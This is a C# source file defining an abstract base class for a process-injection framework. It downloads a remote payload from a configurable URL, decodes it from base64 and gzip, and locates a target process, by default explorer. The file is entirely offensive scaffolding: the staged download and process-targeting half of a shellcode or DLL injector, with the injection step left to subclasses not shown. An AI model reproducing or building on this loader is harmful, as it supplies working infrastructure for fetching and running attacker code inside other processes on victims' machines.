using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
namespace Injection
{
    public abstract class InjectionStrategyAbstract {

        public abstract void Inject<T, U>(EncryptedPayload<T, U> payload);
        public abstract void run();

        public string processName = "explorer";
        public virtual void SetProcessName(string processName)
        {
            this.processName = processName;
        }
        public string processId = null;
        public virtual void SetProcessId(string processId)
        {
            this.processId = processId;
        }
        public string downloadUrl = null;
        public virtual void SetDownloadUrl(string downloadUrl)
        {
            this.downloadUrl = downloadUrl;
        }
        public string payloadLoadPath = null;
        public virtual void SetPayloadLoadPath(string payloadLoadPath)
        {
            this.payloadLoadPath = payloadLoadPath;
        }
        public string payloadType = null;
        public virtual void SetPayloadType(string payloadType)
        {
            this.payloadType = payloadType;
        }
        public string payloadReflectionString = null;
        public virtual void SetPayloadReflectionString(string payloadReflectionString)
        {
            this.payloadReflectionString = payloadReflectionString;
        }

        protected byte[] downloadFromUrl()
        {
            if (string.IsNullOrEmpty(this.downloadUrl))
            {
                Console.WriteLine("Error: Download URL is not set.");
                return null;
            }
            using (HttpClient client = new HttpClient())
            {
                HttpResponseMessage response = client.GetAsync(this.downloadUrl).GetAwaiter().GetResult();
                response.EnsureSuccessStatusCode();
                return response.Content.ReadAsByteArrayAsync().GetAwaiter().GetResult();
            }
        }

        protected byte[] decodeDownloadBytes(byte [] data)
        {
            byte[] decodedData;
            if (this.downloadUrl.EndsWith(".txt")) {
                Console.WriteLine("Decoding data bytes from base64 and decompressing.");
                String base64String = System.Text.Encoding.UTF8.GetString(data);
                byte [] decodedBytes = Convert.FromBase64String(base64String);
                System.IO.Compression.GZipStream gzip = new System.IO.Compression.GZipStream(new MemoryStream(decodedBytes), System.IO.Compression.CompressionMode.Decompress);
                using (MemoryStream ms = new MemoryStream())
                {
                    gzip.CopyTo(ms);
                    decodedData = ms.ToArray();
                }
                Console.WriteLine("Decoded and decompressed bytes.");
            }
            else if (this.downloadUrl.EndsWith(".bin"))
            {
                Console.WriteLine("Using raw binary data.");
                decodedData = data;
            }
            else
            {
                Console.WriteLine("Error: Unsupported download URL format.");
                decodedData = data;                    
            }
            return decodedData;

        }          
        protected byte[] payload;

        protected bool DownloadPayload()
        {
            this.payload = downloadFromUrl();
            if (this.payload == null || this.payload.Length == 0 )
            {
                Console.WriteLine("Error: Failed to download payload from URL.");
                return false;
            }
            return true;
        }

        protected byte[] GetDecodedPayload()
        {
            return decodeDownloadBytes(this.payload);
        }

        protected int GetProcessId()
        {
            Process[] processes = Process.GetProcessesByName(this.processName);
            if (processes.Length == 0)
            {
                Console.WriteLine("Error: Process not found.");
                return -1;
            }
            int pid = processes[0].Id;
            if (this.processId != null && this.processId != "")
            {
                for (int i = 0; i < processes.Length; i++)
                {
                    if (processes[i].Id.ToString() == this.processId)
                    {
                        Console.WriteLine($"Using process ID {this.processId} for injection.");
                        pid = processes[i].Id;
                        break;
                    }
                }
            }
            return pid;
        }
    }
}